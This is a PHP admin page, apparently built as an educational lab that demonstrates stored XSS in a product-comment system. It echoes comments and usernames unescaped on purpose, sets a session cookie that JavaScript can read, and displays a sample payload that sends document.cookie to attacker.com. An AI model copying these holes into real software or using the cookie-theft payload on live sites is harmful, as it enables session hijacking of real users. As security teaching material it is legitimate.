<?php
require_once 'products.php';

// Set PHPSSID cookie if not already set (for XSS cookie theft demonstration)
if (!isset($_COOKIE['PHPSSID'])) {
    // Generate a random session ID
    $randomSessionId = bin2hex(random_bytes(16)); // 32 character hex string
    // Set cookie for 7 days, accessible via JavaScript (no HttpOnly flag for XSS demo)
    setcookie('PHPSSID', $randomSessionId, time() + (7 * 24 * 60 * 60), '/', '', false, false);
    $_COOKIE['PHPSSID'] = $randomSessionId; // Make it available immediately
}

// Handle comment editing
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['action'])) {
    $action = $_POST['action'];
    $productId = isset($_POST['product_id']) ? (int)$_POST['product_id'] : 0;
    $commentIndex = isset($_POST['comment_index']) ? (int)$_POST['comment_index'] : -1;
    
    if (!isset($products[$productId])) {
        die('Invalid product ID');
    }
    
    $commentsFile = __DIR__ . '/comments_' . $productId . '.txt';
    
    if ($action === 'edit') {
        $username = isset($_POST['username']) ? trim($_POST['username']) : 'Anonymous';
        $comment = isset($_POST['comment']) ? trim($_POST['comment']) : '';
        
        if ($comment !== '' && $commentIndex >= 0 && file_exists($commentsFile)) {
            // Load all comments
            $lines = file($commentsFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
            
            if (isset($lines[$commentIndex])) {
                // INTENTIONALLY VULNERABLE: no escaping, stored as-is
                $lines[$commentIndex] = $username . '|||' . $comment;
                file_put_contents($commentsFile, implode("\n", $lines) . "\n", LOCK_EX);
            }
        }
    } elseif ($action === 'delete') {
        if ($commentIndex >= 0 && file_exists($commentsFile)) {
            $lines = file($commentsFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
            
            if (isset($lines[$commentIndex])) {
                unset($lines[$commentIndex]);
                file_put_contents($commentsFile, implode("\n", array_values($lines)) . "\n", LOCK_EX);
            }
        }
    }
    
    // Redirect to avoid form resubmission
    header('Location: admin.php?product_id=' . $productId);
    exit;
}

// Get product ID from query string (optional)
$selectedProductId = isset($_GET['product_id']) ? (int)$_GET['product_id'] : null;

// Load all comments for all products
$allComments = [];
foreach ($products as $product) {
    $commentsFile = __DIR__ . '/comments_' . $product['id'] . '.txt';
    $comments = [];
    
    if (file_exists($commentsFile)) {
        $lines = file($commentsFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        foreach ($lines as $index => $line) {
            $parts = explode('|||', $line, 2);
            $comments[] = [
                'index' => $index,
                'username' => $parts[0],
                'comment' => isset($parts[1]) ? $parts[1] : '',
            ];
        }
    }
    
    $allComments[$product['id']] = $comments;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Admin Panel - Comment Management</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            padding: 20px;
        }
        .admin-container {
            max-width: 1400px;
            margin: 0 auto;
            background: #fff;
            border-radius: 12px;
            box-shadow: 0 10px 40px rgba(0,0,0,0.2);
            overflow: hidden;
        }
        .admin-header {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: #fff;
            padding: 30px;
            text-align: center;
        }
        .admin-header h1 {
            font-size: 32px;
            margin-bottom: 10px;
        }
        .admin-header p {
            opacity: 0.9;
            font-size: 14px;
        }
        .admin-nav {
            background: #f8f9fa;
            padding: 20px 30px;
            border-bottom: 2px solid #e9ecef;
            display: flex;
            gap: 15px;
            flex-wrap: wrap;
        }
        .admin-nav a {
            color: #667eea;
            text-decoration: none;
            padding: 10px 20px;
            border-radius: 6px;
            transition: all 0.3s;
            font-weight: 500;
        }
        .admin-nav a:hover {
            background: #667eea;
            color: #fff;
        }
        .admin-content {
            padding: 30px;
        }
        .product-section {
            margin-bottom: 40px;
            border: 2px solid #e9ecef;
            border-radius: 8px;
            overflow: hidden;
        }
        .product-header {
            background: #f8f9fa;
            padding: 20px;
            border-bottom: 2px solid #e9ecef;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .product-header h2 {
            color: #333;
            font-size: 24px;
        }
        .product-header .comment-count {
            background: #667eea;
            color: #fff;
            padding: 5px 15px;
            border-radius: 20px;
            font-size: 14px;
            font-weight: bold;
        }
        .comments-list {
            padding: 20px;
        }
        .comment-item {
            background: #fff;
            border: 1px solid #e9ecef;
            border-radius: 8px;
            padding: 20px;
            margin-bottom: 15px;
            transition: all 0.3s;
        }
        .comment-item:hover {
            box-shadow: 0 4px 12px rgba(0,0,0,0.1);
            transform: translateY(-2px);
        }
        .comment-header {
            display: flex;
            justify-content: space-between;
            align-items: start;
            margin-bottom: 15px;
        }
        .comment-username {
            font-weight: bold;
            font-size: 16px;
            color: #333;
            margin-bottom: 10px;
        }
        .comment-text {
            color: #555;
            line-height: 1.6;
            white-space: pre-wrap;
            margin-bottom: 15px;
            padding: 15px;
            background: #f8f9fa;
            border-radius: 6px;
            border-left: 4px solid #667eea;
        }
        .comment-actions {
            display: flex;
            gap: 10px;
        }
        .btn {
            padding: 8px 16px;
            border: none;
            border-radius: 6px;
            cursor: pointer;
            font-size: 14px;
            font-weight: 500;
            transition: all 0.3s;
            text-decoration: none;
            display: inline-block;
        }
        .btn-edit {
            background: #28a745;
            color: #fff;
        }
        .btn-edit:hover {
            background: #218838;
        }
        .btn-delete {
            background: #dc3545;
            color: #fff;
        }
        .btn-delete:hover {
            background: #c82333;
        }
        .btn-cancel {
            background: #6c757d;
            color: #fff;
        }
        .btn-cancel:hover {
            background: #5a6268;
        }
        .btn-save {
            background: #007bff;
            color: #fff;
        }
        .btn-save:hover {
            background: #0056b3;
        }
        .edit-form {
            display: none;
            margin-top: 15px;
            padding: 20px;
            background: #f8f9fa;
            border-radius: 8px;
            border: 2px solid #667eea;
        }
        .edit-form.active {
            display: block;
        }
        .form-group {
            margin-bottom: 15px;
        }
        .form-group label {
            display: block;
            margin-bottom: 5px;
            font-weight: 600;
            color: #333;
        }
        .form-group input,
        .form-group textarea {
            width: 100%;
            padding: 10px;
            border: 1px solid #ddd;
            border-radius: 6px;
            font-family: inherit;
            font-size: 14px;
        }
        .form-group textarea {
            min-height: 120px;
            resize: vertical;
        }
        .xss-warning {
            background: #fff3cd;
            border: 2px solid #ffc107;
            border-radius: 6px;
            padding: 15px;
            margin: 20px 0;
            color: #856404;
        }
        .xss-warning strong {
            display: block;
            margin-bottom: 8px;
            font-size: 16px;
        }
        .empty-state {
            text-align: center;
            padding: 40px;
            color: #6c757d;
        }
        .empty-state-icon {
            font-size: 48px;
            margin-bottom: 15px;
        }
        .filter-tabs {
            display: flex;
            gap: 10px;
            margin-bottom: 20px;
            flex-wrap: wrap;
        }
        .filter-tab {
            padding: 10px 20px;
            background: #f8f9fa;
            border: 2px solid #e9ecef;
            border-radius: 6px;
            cursor: pointer;
            transition: all 0.3s;
            text-decoration: none;
            color: #333;
            font-weight: 500;
        }
        .filter-tab:hover,
        .filter-tab.active {
            background: #667eea;
            color: #fff;
            border-color: #667eea;
        }
        .cookie-display {
            background: #e7f3ff;
            border: 2px solid #2196F3;
            border-radius: 8px;
            padding: 15px;
            margin: 20px 0;
            font-family: 'Courier New', monospace;
        }
        .cookie-display strong {
            display: block;
            margin-bottom: 8px;
            color: #1976D2;
            font-size: 14px;
        }
        .cookie-value {
            background: #fff;
            padding: 10px;
            border-radius: 4px;
            border: 1px solid #90CAF9;
            word-break: break-all;
            color: #333;
            font-size: 13px;
        }
    </style>
</head>
<body>
    <div class="admin-container">
        <div class="admin-header">
            <h1>🔐 Admin Panel</h1>
            <p>Comment Management System - Stored XSS Vulnerability Demo</p>
        </div>
        
        <div class="admin-nav">
            <a href="index.php">🏠 Home</a>
            <a href="admin.php">📋 All Comments</a>
            <?php foreach ($products as $product): ?>
                <a href="admin.php?product_id=<?php echo $product['id']; ?>">
                    <?php echo htmlspecialchars($product['name']); ?>
                </a>
            <?php endforeach; ?>
        </div>
        
        <div class="admin-content">
            <div class="xss-warning">
                <strong>⚠️ XSS Vulnerability Notice</strong>
                This admin panel intentionally displays stored XSS payloads without sanitization. 
                Comments are rendered directly, allowing malicious scripts to execute. This is for educational purposes only.
            </div>
            
            <div class="cookie-display">
                <strong>🍪 Current Session Cookie (PHPSSID):</strong>
                <div class="cookie-value">
                    <?php echo isset($_COOKIE['PHPSSID']) ? htmlspecialchars($_COOKIE['PHPSSID']) : 'Not set'; ?>
                </div>
                <div style="margin-top: 10px; font-size: 12px; color: #666;">
                    <strong>💡 XSS Cookie Theft Demo:</strong> Try injecting this payload in a comment to steal the cookie:<br>
                    <code style="background: #fff; padding: 5px; border-radius: 4px; display: inline-block; margin-top: 5px;">
                        &lt;script&gt;alert('Cookie: ' + document.cookie);&lt;/script&gt;
                    </code><br>
                    <code style="background: #fff; padding: 5px; border-radius: 4px; display: inline-block; margin-top: 5px;">
                        &lt;script&gt;new Image().src='http://attacker.com/steal.php?cookie='+document.cookie;&lt;/script&gt;
                    </code>
                </div>
            </div>
            
            <?php if ($selectedProductId && isset($products[$selectedProductId])): ?>
                <?php
                $product = $products[$selectedProductId];
                $comments = $allComments[$selectedProductId];
                ?>
                <div class="product-section">
                    <div class="product-header">
                        <h2><?php echo htmlspecialchars($product['name']); ?></h2>
                        <span class="comment-count"><?php echo count($comments); ?> Comment(s)</span>
                    </div>
                    <div class="comments-list">
                        <?php if (empty($comments)): ?>
                            <div class="empty-state">
                                <div class="empty-state-icon">💬</div>
                                <p>No comments for this product yet.</p>
                            </div>
                        <?php else: ?>
                            <?php foreach ($comments as $comment): ?>
                                <div class="comment-item" id="comment-<?php echo $product['id']; ?>-<?php echo $comment['index']; ?>">
                                    <div class="comment-header">
                                        <div>
                                            <div class="comment-username">
                                                <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                                                <?php echo $comment['username']; ?>
                                            </div>
                                        </div>
                                        <div class="comment-actions">
                                            <button class="btn btn-edit" onclick="toggleEdit(<?php echo $product['id']; ?>, <?php echo $comment['index']; ?>)">
                                                ✏️ Edit
                                            </button>
                                            <form method="POST" style="display: inline;" onsubmit="return confirm('Are you sure you want to delete this comment?');">
                                                <input type="hidden" name="action" value="delete">
                                                <input type="hidden" name="product_id" value="<?php echo $product['id']; ?>">
                                                <input type="hidden" name="comment_index" value="<?php echo $comment['index']; ?>">
                                                <button type="submit" class="btn btn-delete">🗑️ Delete</button>
                                            </form>
                                        </div>
                                    </div>
                                    <div class="comment-text">
                                        <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                                        <?php echo $comment['comment']; ?>
                                    </div>
                                    <div class="edit-form" id="edit-form-<?php echo $product['id']; ?>-<?php echo $comment['index']; ?>">
                                        <form method="POST">
                                            <input type="hidden" name="action" value="edit">
                                            <input type="hidden" name="product_id" value="<?php echo $product['id']; ?>">
                                            <input type="hidden" name="comment_index" value="<?php echo $comment['index']; ?>">
                                            <div class="form-group">
                                                <label>Username:</label>
                                                <input type="text" name="username" value="<?php echo htmlspecialchars($comment['username']); ?>" required>
                                            </div>
                                            <div class="form-group">
                                                <label>Comment:</label>
                                                <textarea name="comment" required><?php echo htmlspecialchars($comment['comment']); ?></textarea>
                                            </div>
                                            <div class="comment-actions">
                                                <button type="submit" class="btn btn-save">💾 Save Changes</button>
                                                <button type="button" class="btn btn-cancel" onclick="toggleEdit(<?php echo $product['id']; ?>, <?php echo $comment['index']; ?>)">
                                                    Cancel
                                                </button>
                                            </div>
                                        </form>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        <?php endif; ?>
                    </div>
                </div>
            <?php else: ?>
                <?php foreach ($products as $product): ?>
                    <?php
                    $comments = $allComments[$product['id']];
                    if (empty($comments)) continue;
                    ?>
                    <div class="product-section">
                        <div class="product-header">
                            <h2>
                                <a href="product.php?id=<?php echo $product['id']; ?>" style="color: #667eea; text-decoration: none;">
                                    <?php echo htmlspecialchars($product['name']); ?>
                                </a>
                            </h2>
                            <span class="comment-count"><?php echo count($comments); ?> Comment(s)</span>
                        </div>
                        <div class="comments-list">
                            <?php foreach ($comments as $comment): ?>
                                <div class="comment-item" id="comment-<?php echo $product['id']; ?>-<?php echo $comment['index']; ?>">
                                    <div class="comment-header">
                                        <div>
                                            <div class="comment-username">
                                                <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                                                <?php echo $comment['username']; ?>
                                            </div>
                                        </div>
                                        <div class="comment-actions">
                                            <a href="admin.php?product_id=<?php echo $product['id']; ?>" class="btn btn-edit">
                                                ✏️ Edit
                                            </a>
                                            <form method="POST" style="display: inline;" onsubmit="return confirm('Are you sure you want to delete this comment?');">
                                                <input type="hidden" name="action" value="delete">
                                                <input type="hidden" name="product_id" value="<?php echo $product['id']; ?>">
                                                <input type="hidden" name="comment_index" value="<?php echo $comment['index']; ?>">
                                                <button type="submit" class="btn btn-delete">🗑️ Delete</button>
                                            </form>
                                        </div>
                                    </div>
                                    <div class="comment-text">
                                        <!-- INTENTIONALLY VULNERABLE: stored XSS (no escaping) -->
                                        <?php echo $comment['comment']; ?>
                                    </div>
                                </div>
                            <?php endforeach; ?>
                        </div>
                    </div>
                <?php endforeach; ?>
                
                <?php
                $totalComments = array_sum(array_map('count', $allComments));
                if ($totalComments === 0):
                ?>
                    <div class="empty-state">
                        <div class="empty-state-icon">💬</div>
                        <p>No comments found across all products.</p>
                        <p style="margin-top: 10px;"><a href="index.php" style="color: #667eea;">Go to products</a> to add comments.</p>
                    </div>
                <?php endif; ?>
            <?php endif; ?>
        </div>
    </div>
    
    <script>
        function toggleEdit(productId, commentIndex) {
            const formId = 'edit-form-' + productId + '-' + commentIndex;
            const form = document.getElementById(formId);
            if (form) {
                form.classList.toggle('active');
            }
        }
    </script>
</body>
</html>
